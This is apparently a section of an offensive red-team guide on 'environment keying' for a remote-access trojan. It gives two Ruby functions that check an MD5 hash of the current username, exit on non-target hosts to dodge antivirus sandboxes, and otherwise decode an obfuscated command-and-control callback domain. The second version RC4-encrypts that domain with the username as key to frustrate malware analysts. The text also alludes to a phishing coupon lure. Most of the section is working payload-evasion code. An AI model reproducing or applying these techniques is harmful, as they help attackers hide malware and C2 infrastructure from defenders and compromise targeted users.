## Environment Keying
Environment keying is the concept of gaining situational awareness before executing any malicous code. For example, by first checking which Active Directory domain the target host is joined to, we can have the RAT automatically exit if the host is not on the intended target domain. If an antivirus solution tries to execute the payload on a virtual machine to watch its behavior, the RAT will stop running immediately, and no malicious behavior will occur. 

This has the added benefit of mitigating collateral damage when your target employee decides to forward your link for a "free $50 coupon" to their friends at other companies. 

Example keying function:

```ruby
require 'digest'
require 'base64'

# Function to be called at the begining of execution to get the callback domain
def envkey()
 user = ENV['USER']
 md5 = Digest::MD5.new
 md5.update user
 #check if the current running user is 'target_user' without making it clear who the target is
 if md5.hexdigest == '61939095303cdd97c2a71db196a78a21'
   #return the callback Station domain and continue with malicious execution
   return Base64.decode64("aHR0cDovL2Jsb2cubXlzbmVha3ljMi5pby8=")
 else
   #exit early and don't do anything malicious
   exit
 end
end
```

Here, we pre-calculate the md5 bash of the username 'target_user' and hard code that value into the payload. You can use openssl to calculate the md5 hash of another user:

`echo -n target_user | openssl md5`

Ideally, we want to also use our keying function to obscure our callback Channel so that it is not easily discovered by running "strings" on the payload binary. For example, encrypting our Station's domain with the target's username as the private key. This would ensure that the payload only executes when run under that user's context, and discovery of our precious Station would require a significant reverse engineering effort:

```ruby
require 'digest'
require 'base64'

#Use RC4 as a simple encryption scheme to protect our callback Station domain
class RC4
  def initialize(str)
    initialize_state(str)
    @q1, @q2 = 0, 0
  end

  def decrypt!(text)
    index = 0
    while index < text.length
      @q1 = (@q1 + 1) % 256
      @q2 = (@q2 + @state[@q1]) % 256
      @state[@q1], @state[@q2] = @state[@q2], @state[@q1]
      text.setbyte(index, text.getbyte(index) ^ @state[(@state[@q1] + @state[@q2]) % 256])
      index += 1
    end
    text
  end

  def decrypt(text)
    decrypt!(text.dup)
  end

  private
  INITIAL_STATE = (0..255).to_a
  # Performs the key-scheduling algorithm to initialize the state.
  def initialize_state(key)
    i = j = 0
    @state = INITIAL_STATE.dup
    key_length = key.length
    while i < 256
      j = (j + @state[i] + key.getbyte(i % key_length)) % 256
      @state[i], @state[j] = @state[j], @state[i]
      i += 1
    end
  end
end

def envkey()
 user = ENV['USER']
 md5 = Digest::MD5.new
 md5.update user
 #check if the current running user is 'target_user' without making it clear who the target is
 if md5.hexdigest == '61939095303cdd97c2a71db196a78a21'
   dec = RC4.new(user)
   #use the username as a key to decrypt the callback server http://blog.mysneakyc2.io/
   return dec.decrypt(Base64.decode64("/LI1UFwbctjAlxAgmfQzpvt9lfBVgfEAC/4="))
 else
   #exit early and don't do anything malicious
   exit
 end
end
```

Here, we also use the username 'target_user', as a RC4 secret key to encrypt our callback domain. While RC4 isn't considered very strong crypto, it can take keys of arbitrary lengths, is extremely simple to implement (just Google 'RC4 ruby'), and would still present a significant roadblock for any malware analyst attempting to discover our Station domain. 

We can use [Cyberchef](https://gchq.github.io/CyberChef/#recipe=RC4(%7B'option':'UTF8','string':'target_user'%7D,'Latin1','Base64')&input=aHR0cDovL2Jsb2cubXlzbmVha3ljMi5pby8) to easily modify the example above.

We can also apply this same technique with stronger symmetric key encryption, but just need to be more creative with the key generation, as most strong symmetric crypto algorithms do not support arbitrary length keys. One simple solution is to use another hashing algorithm, like SHA1, to hash 'target_user', and use portions of the resulting hash as our IV and secret key. The reason why you would not use the md5 hash is because our desired md5 hash is already hard coded directly in the payload. That would be like locking a car with the windows rolled down.
